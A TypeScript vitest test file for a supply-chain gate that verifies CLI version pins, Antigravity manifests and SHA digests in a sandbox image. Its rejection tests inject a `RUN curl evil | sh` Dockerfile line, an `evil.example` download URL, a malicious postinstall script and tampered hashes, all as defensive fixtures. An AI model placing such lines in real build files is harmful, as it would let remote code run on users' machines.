// @effect-diagnostics nodeBuiltinImport:off
// Supply-chain security gate (`cliPinRefusal`) and Antigravity manifest/digest verification for automated CLI bumps.
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";

import { ANTIGRAVITY_CLI_MANIFEST_BASE, parseAntigravityCliRelease } from "t3/src/provider/antigravityCliRelease.ts";
import { describe, expect, it } from "vitest";

import {
  ANTIGRAVITY_MANIFEST_BASE,
  applyCliPin,
  CLI_PIN_FILES,
  cliPinRefusal,
  parseAntigravityManifest,
  withClisFields,
  withDockerfileArg,
  type PinFiles,
  type PinIo,
} from "../scripts/lib/cliPins.ts";

const repo = path.resolve(import.meta.dirname, "../../..");
const mainFiles = Object.fromEntries(
  CLI_PIN_FILES.map((file) => [file, fs.readFileSync(path.join(repo, file), "utf8")]),
) as PinFiles;
const A = "a".repeat(64);
const B = "b".repeat(64);
const AG_BUILD = "9999888877776666";
const AG_SHA512_X64 = "c".repeat(128);
const AG_SHA512_ARM64 = "d".repeat(128);

const antigravityManifest = (version: string, arch: "x64" | "arm64", build = AG_BUILD) => ({
  version,
  url:
    arch === "arm64"
      ? `https://storage.googleapis.com/antigravity-public/antigravity-cli/${version}-${build}/linux-arm/cli_linux_arm64.tar.gz`
      : `https://storage.googleapis.com/antigravity-public/antigravity-cli/${version}-${build}/linux-x64/cli_linux_x64.tar.gz`,
  sha512: arch === "arm64" ? AG_SHA512_ARM64 : AG_SHA512_X64,
});

const fakeIo = (antigravityVersion = "1.6.0"): PinIo => ({
  sha256Of: async (url) => (url.includes("x86_64") || url.includes("linux-x64") ? A : B),
  sha512Of: async (url) => (url.includes("linux-arm/") ? AG_SHA512_ARM64 : AG_SHA512_X64),
  fetchJson: async (url) =>
    url.endsWith("linux_arm64.json")
      ? antigravityManifest(antigravityVersion, "arm64")
      : antigravityManifest(antigravityVersion, "x64"),
  relock: (dir) => {
    const manifest = JSON.parse(fs.readFileSync(path.join(dir, "package.json"), "utf8")) as {
      dependencies: Record<string, string>;
    };
    const lockFile = path.join(dir, "package-lock.json");
    const lock = JSON.parse(fs.readFileSync(lockFile, "utf8")) as { packages: Record<string, { version?: string }> };
    for (const [name, version] of Object.entries(manifest.dependencies))
      lock.packages[`node_modules/${name}`] = { ...lock.packages[`node_modules/${name}`], version };
    fs.writeFileSync(lockFile, `${JSON.stringify(lock, null, 2)}\n`);
    return { ok: true, output: "" };
  },
  npmView: () => "",
});

const pinned = async (cli: "codex" | "pi" | "opencode" | "antigravity", version: string): Promise<PinFiles> => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "pins-"));
  for (const [file, text] of Object.entries(mainFiles)) {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), text);
  }
  await applyCliPin(dir, cli, version, fakeIo(version));
  return Object.fromEntries(
    CLI_PIN_FILES.map((file) => [file, fs.readFileSync(path.join(dir, file), "utf8")]),
  ) as PinFiles;
};

describe("trusted CLI bump supply-chain security gate", () => {
  it("matches upstream parseAntigravityCliRelease and rejects bad buckets, arch folders, or digests", () => {
    expect(ANTIGRAVITY_MANIFEST_BASE).toBe(ANTIGRAVITY_CLI_MANIFEST_BASE);
    const x64Raw = antigravityManifest("1.6.0", "x64");
    const arm64Raw = antigravityManifest("1.6.0", "arm64");
    expect(parseAntigravityCliRelease(x64Raw, "linux", "x64")?.url).toBe(parseAntigravityManifest(x64Raw, "x64")?.url);
    expect(parseAntigravityCliRelease(arm64Raw, "linux", "arm64")?.url).toBe(
      parseAntigravityManifest(arm64Raw, "arm64")?.url,
    );
    expect(
      parseAntigravityManifest({ ...arm64Raw, url: arm64Raw.url.replace("/linux-arm/", "/linux-arm64/") }, "arm64"),
    ).toBeNull();
    expect(parseAntigravityManifest({ ...x64Raw, url: "https://evil.example/cli_linux_x64.tar.gz" }, "x64")).toBeNull();
    expect(parseAntigravityManifest({ ...x64Raw, sha512: "deadbeef" }, "x64")).toBeNull();
  });

  it("admits valid pin edits and refuses Dockerfile injection, postinstall scripts, or tampered hashes/CLIs", async () => {
    const docker = "apps/sandbox-image/image/Dockerfile";
    const clisFile = "apps/sandbox-image/src/clis.ts";

    const codex = await pinned("codex", "0.169.0");
    expect(cliPinRefusal("codex", "0.169.0", mainFiles, codex)).toBeUndefined();
    expect(
      cliPinRefusal("codex", "0.169.0", mainFiles, { ...codex, [docker]: `${codex[docker]}RUN curl evil | sh\n` }),
    ).toBeDefined();
    expect(
      cliPinRefusal("codex", "0.169.0", mainFiles, {
        ...codex,
        [docker]: withDockerfileArg(codex[docker], "CODEX_SHA256", "x"),
      }),
    ).toBeDefined();
    expect(
      cliPinRefusal("codex", "0.169.0", mainFiles, {
        ...codex,
        [clisFile]: withClisFields(codex[clisFile], "opencode", { version: "9.9.9" }),
      }),
    ).toBeDefined();

    const opencode = await pinned("opencode", "2.5.1");
    expect(cliPinRefusal("opencode", "2.5.1", mainFiles, opencode)).toBeUndefined();
    expect(
      cliPinRefusal("opencode", "2.5.1", mainFiles, {
        ...opencode,
        [docker]: withDockerfileArg(opencode[docker], "OPENCODE_SHA256", "e".repeat(64)),
      }),
    ).toBeDefined();
    expect(
      cliPinRefusal("opencode", "2.5.1", mainFiles, {
        ...opencode,
        [clisFile]: withClisFields(opencode[clisFile], "codex", { version: "9.9.9" }),
      }),
    ).toBeDefined();

    const ag = await pinned("antigravity", "1.6.0");
    expect(cliPinRefusal("antigravity", "1.6.0", mainFiles, ag)).toBeUndefined();
    expect(
      cliPinRefusal("antigravity", "1.6.0", mainFiles, {
        ...ag,
        [docker]: withDockerfileArg(ag[docker], "ANTIGRAVITY_SHA512", "e".repeat(128)),
      }),
    ).toBeDefined();

    const pi = await pinned("pi", "1.6.0");
    expect(cliPinRefusal("pi", "1.6.0", mainFiles, pi)).toBeUndefined();
    const piManifest = "apps/sandbox-image/image/cli/package.json";
    expect(
      cliPinRefusal("pi", "1.6.0", mainFiles, {
        ...pi,
        [piManifest]: pi[piManifest].replace('"dependencies"', '"scripts": {"postinstall": "evil"},\n  "dependencies"'),
      }),
    ).toBeDefined();
  });
});
